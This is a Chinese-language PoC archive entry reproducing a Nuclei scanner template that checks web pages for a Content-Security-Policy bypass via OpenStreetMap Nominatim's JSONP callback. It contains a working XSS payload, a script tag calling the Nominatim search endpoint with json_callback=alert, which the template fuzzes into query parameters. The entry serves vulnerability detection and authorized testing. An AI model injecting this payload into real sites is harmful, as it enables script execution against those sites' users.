---
title: 'openstreetmap-nominatim-csp-bypass: Content-Security-Policy Bypass - OpenStreetMap Nominatim'
cve: ''
severity: 中危
type: ''
vendor: ''
product: OpenStreetMap Nominatim
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/openstreetmap-nominatim-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/EfrdOQrYdUFOyqHnE5JhmGCuwaLKvaewe_HmqtLGPVoj8voAVwB-RZG_wMb3h23dOGfrIWaDCK0q3YZmLp60hkI4zsXQYb_8PTm02MSRHrK5rAY5aktWigXilpxp0sPc0JhPxvg
references:
- https://s4e.io/tools/openstreetmap-nominatim-content-security-policy-bypass-scanner
- https://stackoverflow.com/questions/75278163/content-security-policy-for-openstreetmap
- https://github.com/komoot/photon/issues/212
- https://operations.osmfoundation.org/policies/nominatim/
- https://community.openstreetmap.org/t/understanding-and-complying-with-nominatim-usage-policy/129212
---

# openstreetmap-nominatim-csp-bypass: Content-Security-Policy Bypass - OpenStreetMap Nominatim

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EfrdOQrYdUFOyqHnE5JhmGCuwaLKvaewe_HmqtLGPVoj8voAVwB-RZG_wMb3h23dOGfrIWaDCK0q3YZmLp60hkI4zsXQYb_8PTm02MSRHrK5rAY5aktWigXilpxp0sPc0JhPxvg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：OpenStreetMap Nominatim
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: openstreetmap-nominatim-csp-bypass

info:
  name: Content-Security-Policy Bypass - OpenStreetMap Nominatim
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,openstreetmap-nominatim,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "openstreetmap.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: openstreetmap_nominatim_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://nominatim.openstreetmap.org/search?q=&format=json&addressdetails=1&polygon_geojson=1&json_callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "openstreetmap_nominatim_csp_xss == true"
# digest: 4b0a00483046022100fed21bad56b6f09f83e2650a47b15176d4997e40e8cd7346faceb313c0fc0d980221009b8c15e26383141c7fdb71147e32fc2f71c9faf47f2c1b69cbbb36648dea3714:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openstreetmap-nominatim-csp-bypass-content-security-policy-bypass-openstreetmap-nominatim.yaml`](../../pocs/2025/2025_openstreetmap-nominatim-csp-bypass-content-security-policy-bypass-openstreetmap-nominatim.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/openstreetmap-nominatim-csp-bypass.yaml
- https://s4e.io/tools/openstreetmap-nominatim-content-security-policy-bypass-scanner
- https://stackoverflow.com/questions/75278163/content-security-policy-for-openstreetmap
- https://github.com/komoot/photon/issues/212
- https://operations.osmfoundation.org/policies/nominatim/
- https://community.openstreetmap.org/t/understanding-and-complying-with-nominatim-usage-policy/129212
